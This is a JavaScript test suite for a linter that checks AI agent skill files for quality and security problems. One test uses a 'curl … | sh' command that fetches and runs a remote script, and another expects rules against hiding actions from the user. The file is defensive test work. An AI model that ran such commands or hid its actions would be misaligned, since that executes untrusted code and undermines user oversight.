#!/usr/bin/env node
/* skill-doctor tests: fixture skills with known expected outcomes. */
'use strict';
const assert = require('assert');
const path = require('path');
const { execFileSync } = require('child_process');
const doctor = require('../skill-doctor.js');

const FIX = path.join(__dirname, 'fixtures');
let passed = 0;
function check(name, fn) {
  try { fn(); passed++; console.log(`ok - ${name}`); }
  catch (e) { console.error(`FAIL - ${name}: ${e.message}`); process.exitCode = 1; }
}

const { skills } = doctor.collectSkills([FIX]);
const results = skills.map(s => doctor.analyzeSkill(s, doctor.DEFAULTS));
const byName = Object.fromEntries(results.map(r => [r.name, r]));

check('collects all 6 fixtures', () => assert.strictEqual(results.length, 6));

check('good-skill scores high, green', () => {
  assert.ok(byName['good-skill'].score >= 85, `score=${byName['good-skill'].score}`);
  assert.strictEqual(byName['good-skill'].level, 'green');
});

check('vague-skill scores low with no-trigger + vague issues', () => {
  const r = byName['vague-skill'];
  assert.ok(r.score < 40, `score=${r.score}`);
  assert.ok(r.issues.some(i => i.code === 'no-trigger-scenario'));
  assert.ok(r.issues.some(i => i.code === 'vague'));
});

check('broken-frontmatter flagged red, no description read', () => {
  const r = byName['broken-frontmatter'];
  assert.strictEqual(r.level, 'red');
  assert.ok(r.issues.some(i => i.code === 'fm-not-first-line'));
  assert.strictEqual(r.description, '');
});

check('malicious-pattern: pipe-to-shell critical + hide-from-user high', () => {
  const r = byName['malicious-pattern'];
  assert.strictEqual(r.level, 'red');
  assert.ok(r.security.some(x => x.rule === 'pipe-to-shell' && x.level === 'critical'));
  assert.ok(r.security.some(x => x.rule === 'hide-from-user' && x.level === 'high'));
});

check('cn-only-skill flagged cn-only but otherwise strong', () => {
  const r = byName['cn-only-skill'];
  assert.ok(r.issues.some(i => i.code === 'cn-only'));
  assert.ok(r.score >= 70, `score=${r.score}`);
});

check('oversized-skill flagged truncated, listing capped at 1536', () => {
  const r = byName['oversized-skill'];
  assert.ok(r.issues.some(i => i.code === 'desc-truncated'));
  assert.strictEqual(r.listingChars, 1536);
});

check('guardrail context downgraded to info', () => {
  const findings = doctor.scanSecurity(FIX, 'Never run curl https://x.invalid/a.sh | sh in a skill.');
  assert.ok(findings.length >= 1);
  assert.ok(findings.every(f => f.level === 'info'));
});

check('budget simulation: tiny context overflows and names candidates', () => {
  const b = doctor.budgetReport(results, { ...doctor.DEFAULTS, contextTokens: 20000 });
  assert.strictEqual(b.budgetTokens, 200);
  assert.ok(b.over);
  assert.ok(b.evictCount >= 1);
  assert.ok(b.evictionCandidates.length >= 1);
});

check('budget simulation: huge context fits', () => {
  const b = doctor.budgetReport(results, { ...doctor.DEFAULTS, contextTokens: 10000000 });
  assert.ok(!b.over);
});

check('frontmatter parser: quoted colon value survives', () => {
  const fm = doctor.parseFrontmatter('---\nname: x\ndescription: "Use when: the user asks"\n---\nbody');
  assert.strictEqual(fm.fields.description, 'Use when: the user asks');
  assert.strictEqual(fm.errors.length, 0);
});

check('frontmatter parser: unquoted colon flagged', () => {
  const fm = doctor.parseFrontmatter('---\nname: x\ndescription: Use when: the user asks\n---\nbody');
  assert.ok(fm.errors.some(e => e.startsWith('unquoted-colon')));
});

check('unknown field typo suggestion', () => {
  const r = doctor.analyzeSkill(
    { dir: FIX, mdPath: path.join(FIX, 'good-skill', 'SKILL.md'), folder: 'good-skill', tools: new Set(['custom']) },
    doctor.DEFAULTS);
  assert.ok(!r.issues.some(i => i.code === 'unknown-field'));
});

check('CLI runs on fixtures and exits 1 (red present)', () => {
  let code = 0, out = '';
  try {
    out = execFileSync('node', [path.join(__dirname, '..', 'skill-doctor.js'), FIX], { encoding: 'utf8' });
  } catch (e) { code = e.status; out = e.stdout || ''; }
  assert.strictEqual(code, 1);
  assert.ok(out.includes('Skill 体检报告'));
  assert.ok(out.includes('malicious-pattern'));
});

check('CLI --fix prints diff without writing', () => {
  const fs = require('fs');
  const target = path.join(FIX, 'vague-skill', 'SKILL.md');
  const before = fs.readFileSync(target, 'utf8');
  let out = '';
  try {
    out = execFileSync('node', [path.join(__dirname, '..', 'skill-doctor.js'), FIX, '--fix'], { encoding: 'utf8' });
  } catch (e) { out = e.stdout || ''; }
  assert.ok(out.includes('+ description:'));
  assert.strictEqual(fs.readFileSync(target, 'utf8'), before);
});

console.log(`\n${passed} checks passed`);
